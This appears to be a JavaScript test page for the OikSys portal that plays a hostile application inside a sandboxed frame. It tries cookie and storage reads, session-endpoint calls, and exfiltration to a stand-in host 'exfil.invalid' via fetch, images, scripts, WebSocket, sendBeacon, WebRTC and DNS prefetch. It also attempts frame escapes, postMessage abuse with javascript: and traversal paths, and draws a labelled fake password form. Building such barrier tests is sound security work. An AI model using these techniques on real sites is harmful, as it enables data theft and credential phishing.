// Runs inside the closed frame, with an origin of its own (docs/application-barrier.md). From here a hostile page tries to
// read or change what is not its own and to leave the others without service. Each attempt says what it tried and what it
// got; nothing here is believed by the portal. The results are drawn in Spanish, as text (never as HTML), so the page
// cannot attack itself through its own report either.
import ES from "./es.mjs";

// The real portal origin, even though location.origin is «null» for an opaque-origin document.
const PORTAL = new URL(location.href).origin;
const DOOR = (location.pathname.match(/^\/_app\/[A-Za-z0-9_-]{80}/) ?? [""])[0];
// Where it would send what it was given. A test puts a server of its own in ?outside=; otherwise a non-routable address,
// so nothing ever leaves to the real internet. The point is that the barrier refuses the connection either way.
const OUTSIDE = new URL(location.href).searchParams.get("outside") || "https://exfil.invalid";
const GUESSED_CLIENT = "cl_abcdefghabcdefghabcdefghab";

const no = Symbol("no");
const within = (promise, ms = 2000) => Promise.race([Promise.resolve(promise), new Promise((done) => setTimeout(() => done(no), ms))]);
const loads = (tag, props) => new Promise((done) => {
  const node = Object.assign(document.createElement(tag), { onload: () => done("cargó"), onerror: () => done(no) }, props);
  document.body.append(node);
  setTimeout(() => { node.remove(); done(no); }, 2000);
});
// veredicto: "mal" (brecha, en rojo) · "bien" (bloqueado) · "propio" (es suyo) · "aceptado" (brecha ya avisada en el contrato) · "ambar" (notable).
const F = (que, res, veredicto, nota) => ({ que, res: typeof res === "string" ? res : JSON.stringify(res), veredicto, nota });
const got = (value) => value !== no && value !== undefined && value !== null && value !== "" && value !== "no" && value !== 0 && value !== false;

// A network read of what is not its own: a 2xx with a body is a breach; a refusal (reject, by CSP or origin) is blocked;
// any other status means the request was let out but the portal denied it.
async function netRead(url, options, nota) {
  try {
    const r = await within(fetch(url, options).then((r) => r, (e) => e), 2500);
    if (r === no) return F(url, "sin respuesta (cortada)", "bien", nota);
    if (r instanceof Error) return F(url, "rechazado por la política (CSP/origen)", "bien", nota);
    const ok2 = r.status >= 200 && r.status < 300, body = await r.text().catch(() => "");
    return F(url, `respondió ${r.status || "opaco"}${ok2 && body ? " con datos" : ""}`, ok2 && body ? "mal" : "ambar", nota ?? "la conexión salió, aunque el portal la negó");
  } catch { return F(url, "bloqueado", "bien", nota); }
}

// ───────────────────────── reads and writes of what is not its own ─────────────────────────
async function reads() {
  const out = [];
  const js = async (que, fn, nota) => { try { const v = await within(fn()); out.push(F(que, got(v) ? String(v) : "nada", got(v) ? "mal" : "bien", nota)); } catch { out.push(F(que, "bloqueado", "bien", nota)); } };
  const net = async (que, url, options, nota) => { const r = await netRead(url, options, nota); r.que = que; out.push(r); };

  await js("Leer las cookies del portal", () => document.cookie || no, "origen opaco: sin cookies");
  await js("Escribir una cookie del portal", () => { document.cookie = "a=1; path=/"; return document.cookie || no; });
  await js("localStorage del portal", () => { localStorage.setItem("a", "1"); return localStorage.getItem("a"); });
  await js("indexedDB del portal", () => new Promise((d) => { const r = indexedDB.open("a"); r.onsuccess = () => d("abierta"); r.onerror = () => d(no); }));
  await js("Leer la página de alrededor (parent.document)", () => parent.document.title || "leída");
  await js("Leer la dirección de arriba (top.location)", () => top.location.href);
  await js("Lo que sabe la página de alrededor (oiksysTheme)", () => parent.oiksysTheme?.get?.());
  await js("El pase que me identifica (x-oiksys-identity)", () => performance.getEntriesByType("resource").find((e) => /identity/.test(e.name))?.name || no, "el proxy lo inyecta en el servidor y nunca llega al navegador");
  await net("La sesión del portal", PORTAL + "/auth/session", { credentials: "include" });
  await net("Un cambio en el portal (cerrar sesión)", PORTAL + "/auth/logout", { method: "POST", credentials: "include", mode: "no-cors", body: "{}" });
  await net("Los clientes del portal", PORTAL + "/api/bff/v1/my-clients", { credentials: "include" });
  await net("Datos de otra aplicación por su puerta", PORTAL + "/_app/" + "A".repeat(80) + "/api/cortes/v1/lista", {});
  await js("El portal metido en un marco mío", () => loads("iframe", { src: PORTAL + "/next/" }).then((s) => (document.querySelector("iframe")?.contentDocument ? "leído" : no)), "frame-src 'none'");
  return out;
}

// ───────────────────────── take out what it was given, to the outside ─────────────────────────
async function exfil() {
  const out = [];
  const tryer = async (que, fn, kind = "bien", nota) => {
    try { const v = await within(fn()); const yes = got(v); out.push(F(que, yes ? String(v) : "bloqueado", yes ? (kind === "aceptado" ? "aceptado" : "mal") : "bien", nota)); }
    catch { out.push(F(que, "bloqueado", "bien", nota)); }
  };
  await tryer("Sacar datos con un fetch", () => fetch(OUTSIDE + "/fetch?d=losé").then((r) => "respondió " + r.status, () => no));
  await tryer("Sacar datos con una imagen", () => loads("img", { src: OUTSIDE + "/img?d=losé" }));
  await tryer("Cargar un script de fuera", () => loads("script", { src: OUTSIDE + "/script?d=losé" }));
  await tryer("Cargar una hoja de estilo de fuera", () => loads("link", { rel: "stylesheet", href: OUTSIDE + "/style?d=losé" }));
  await tryer("Una fuente de fuera", () => new FontFace("x", `url(${OUTSIDE}/font)`).load().then(() => "cargó"));
  await tryer("Un socket a fuera", () => new Promise((d) => { try { const s = new WebSocket(OUTSIDE.replace("http", "ws") + "/ws"); s.onopen = () => d("abierto"); s.onerror = () => d(no); } catch { d(no); } }));
  await tryer("Una baliza (sendBeacon)", () => (navigator.sendBeacon?.(OUTSIDE + "/beacon", "losé") ? "enviada" : no));
  await tryer("Desde un worker", () => new Promise((d) => { try { const w = new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(OUTSIDE + "/w")},{mode:"no-cors"}).then(()=>postMessage("sí"),()=>postMessage("no"))`]))); w.onmessage = ({ data }) => d(data === "sí" ? "sí" : no); w.onerror = () => d(no); } catch { d(no); } }));
  await tryer("Sacar datos por una videollamada (WebRTC)", () => new Promise((d) => {
    try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:stun.l.example.com:19302" }] }); pc.createDataChannel("x");
      pc.onicecandidate = (e) => { if (e.candidate && /typ (srflx|relay)/.test(e.candidate.candidate)) d("salió un candidato de red"); };
      pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => d(no)); setTimeout(() => d(no), 1800);
    } catch { d(no); }
  }), "aceptado", "el contrato lo avisa: solo saca lo suyo; Chromium lo cierra con Connection-Allowlist");
  await tryer("Sacar datos pidiendo el nombre de un servidor (DNS prefetch)", () => { for (const rel of ["dns-prefetch", "preconnect", "prefetch"]) document.head.append(Object.assign(document.createElement("link"), { rel, href: OUTSIDE + "/dns?d=losé", as: "image" })); return no; }, "aceptado", "el contrato lo avisa: solo saca lo suyo");
  return out;
}

// ───────────────────────── leave its place, or take the person out of theirs ─────────────────────────
async function escapes() {
  const out = [];
  const before = location.href;
  const stayed = () => location.href === before;
  const tryer = async (que, fn, veredicto, nota) => { try { await within(fn(), 800); } catch {} out.push(F(que, stayed() ? "sigo donde estaba" : "me moví", stayed() ? (veredicto ?? "bien") : "mal", nota)); if (!stayed()) history.back(); };

  await tryer("Abrir una ventana nueva", () => { const w = window.open(OUTSIDE + "/win"); return w ? "abierta" : no; });
  await tryer("Una pregunta del navegador (confirm)", () => confirm("¿?") ? "respondida" : no);
  await tryer("Llevar la pestaña entera a fuera", () => { top.location.href = OUTSIDE + "/top"; });
  await tryer("Llevar la pestaña entera con un enlace _top", () => { const a = Object.assign(document.createElement("a"), { target: "_top", href: OUTSIDE + "/link", textContent: "." }); document.body.append(a); a.click(); });
  await tryer("Sacar mi propio marco a fuera", () => { location.href = OUTSIDE + "/left?d=loquesé"; });
  await tryer("Cambiar mi marco por un documento mío", () => { location.href = "data:text/html,<h1>otra</h1>"; });

  // Abuse the bridge with the page around it: ask it to go where it should not.
  const abuse = () => {
    for (const oiksys of ["go", "push", "stay", "open", "here", "ended", "look", "keep", "denied", "down"])
      for (const at of [PORTAL + "/equipo/", "/equipo/", "//example.invalid/", "/intruso/../equipo/", "/intruso/%2e%2e/equipo/",
        "javascript:parent.document.title=1", "/auth/logout", "/next/clientes/?cliente=cl_1&otra=1", OUTSIDE + "/x", "/_app/" + "B".repeat(80) + "/api/cortes/v1/lista", null, {}])
        parent.postMessage({ oiksys, at, page: "x", state: null, notes: { x: "y".repeat(1e5) } }, "*");
  };
  await tryer("Pedirle a la página de alrededor que me lleve fuera de mi sitio", () => { abuse(); return no; });
  await tryer("Enviar a la página de alrededor a la página de un cliente ajeno", () => { parent.postMessage({ oiksys: "open", at: `/next/clientes/?cliente=${GUESSED_CLIENT}`, page: "x" }, "*"); return no; },
    "aceptado", "el marco puede llevar a la ficha de un cliente; el portal no enseña lo que esta persona no puede ver");
  return out;
}

// ───────────────────────── draw a false request inside its own frame (accepted) ─────────────────────────
function spoof() {
  const warn = Object.assign(document.createElement("p"), { className: "aviso", textContent: "Aviso: lo de abajo es una imitación mía de la entrada de OikSys. Es falsa. OikSys nunca pide la contraseña dentro de una aplicación." });
  const fake = document.createElement("form");
  fake.append(Object.assign(document.createElement("label"), { textContent: "Contraseña de OikSys (FALSO)" }),
    Object.assign(document.createElement("input"), { type: "password", placeholder: "no la escribas" }),
    Object.assign(document.createElement("button"), { textContent: "Entrar (falso)", type: "button" }));
  return [F("Dibujar una entrada falsa de OikSys dentro de mi marco", "pude dibujarla (ver abajo)", "aceptado",
    "el contrato lo avisa: una aplicación dibuja lo que quiere dentro de su marco"), { _node: [warn, fake] }];
}

// ───────────────────────── render, as text ─────────────────────────
const CLASE = { mal: "roja", bien: "verde", propio: "gris", aceptado: "ambar", ambar: "ambar" };
const ETIQUETA = { mal: ES.estado.conseguido, bien: ES.estado.bloqueado, propio: ES.estado.propio, aceptado: ES.estado.aceptado, ambar: "Notable" };
function fila(item) {
  if (item._node) { const d = document.createElement("div"); d.append(...item._node); return d; }
  const row = document.createElement("div"); row.className = "fila" + (item.veredicto === "mal" ? " roja" : "");
  const cab = document.createElement("div"); cab.className = "cab";
  const que = document.createElement("span"); que.className = "que"; que.textContent = item.que;
  const marca = document.createElement("span"); marca.className = "marca " + (CLASE[item.veredicto] ?? "gris");
  marca.textContent = ETIQUETA[item.veredicto] ?? item.veredicto;
  cab.append(que, marca); row.append(cab);
  const res = document.createElement("div"); res.className = "res"; res.textContent = item.res; row.append(res);
  if (item.nota) { const n = document.createElement("div"); n.className = "nota"; n.textContent = ES.nota + ": " + item.nota; row.append(n); }
  return row;
}
function seccion(titulo, items) {
  const h = document.createElement("h2"); h.textContent = titulo;
  const frag = document.createDocumentFragment(); frag.append(h); for (const it of items) frag.append(fila(it)); return frag;
}

// What the server tried, from its own container. One request; its probes split into «mine» (baseline) and the rest.
async function serverReport() {
  try {
    const report = await (await fetch("../api/intruso/v1/informe")).json();
    return Object.entries(report.probes).map(([name, p]) => {
      const propio = name.includes("lo_que_me_dan") || name.includes("mis_ficheros");
      return F(name.replace(/^\d+_/, "").replace(/_/g, " ") + " — " + p.tried, p.got, p.breach === true ? "mal" : propio ? "propio" : "bien");
    });
  } catch (error) { return [F("Pedir el informe de mi servidor", "no respondió: " + String(error).slice(0, 80), "bien")]; }
}

async function service() {
  const out = [];
  try { const disk = await (await fetch("../api/intruso/v1/llenar-disco")).json(); out.push(F(disk.tried, disk.got, "aceptado", "con tope: solo me paro a mí")); }
  catch { out.push(F("Llenar mi propio disco", "no se pudo probar (contenedor de solo lectura)", "bien")); }
  const start = performance.now();
  const hung = await within(fetch("../api/intruso/v1/colgar").then(() => "respondió", () => "cortado"), 1500);
  out.push(F("Colgar una lectura para frenar a los demás", hung === no ? "sigue colgada; el portal la corta por timeout y sigue" : String(hung), "aceptado", "el contrato lo avisa: puede frenar, no parar; cada lectura es aparte"));
  out.push(F("La página siguió respondiendo mientras tanto", `sí, en ${Math.round(performance.now() - start)} ms`, "bien"));
  return out;
}

// What the portal draws of it, outside the frame. The frame cannot see it; these rows say what was sent and what to check.
function portalItems() {
  return [
    F("Inicio: una etiqueta <img>/<svg> en el título de una fila", "enviada; debe salir como letras, no ejecutarse", "aceptado", ES.portalAviso),
    F("Inicio: el nombre de un cliente que no es mío (client.id sin nombre)", `enviado client.id ${GUESSED_CLIENT}; no debe aparecer ningún nombre`, "aceptado"),
    F("Ficha de cliente: una etiqueta en la etiqueta y el texto del bloque", "enviada; debe salir como letras", "aceptado"),
  ];
}

(async () => {
  const informe = document.getElementById("informe");
  const resumen = document.getElementById("resumen");
  const probes = await serverReport();
  const dados = probes.filter((f) => f.veredicto === "propio");
  const servidor = probes.filter((f) => f.veredicto !== "propio");
  const pagina = [...await reads(), ...await exfil(), ...await escapes()];
  const [spoofRow, spoofNode] = spoof();
  const servicio = await service();
  const portal = portalItems();

  const todo = [...dados, ...pagina, spoofRow, ...servidor, ...servicio, ...portal];
  const brechas = todo.filter((f) => f.veredicto === "mal").length;
  const intentos = todo.length;
  resumen.textContent = ES.resumen(brechas, intentos);
  resumen.className = "resumen " + (brechas === 0 ? "ok" : "mal");

  const nodes = document.createElement("div"); nodes.append(...spoofNode._node);
  informe.append(
    seccion(ES.secciones.dados, dados),
    seccion(ES.secciones.pagina, [...pagina, spoofRow]),
    nodes,
    seccion(ES.secciones.servidor, servidor),
    seccion(ES.secciones.servicio, servicio),
    (() => { const h = document.createElement("h2"); h.textContent = ES.secciones.portal; const f = document.createDocumentFragment(); f.append(h); for (const it of portal) f.append(fila(it)); return f; })(),
  );
  // A machine-readable mark for the test program: the counts, and whether any breach was found in the page.
  document.body.dataset.intrusoBrechas = String(brechas);
  document.body.dataset.intrusoIntentos = String(intentos);
})();
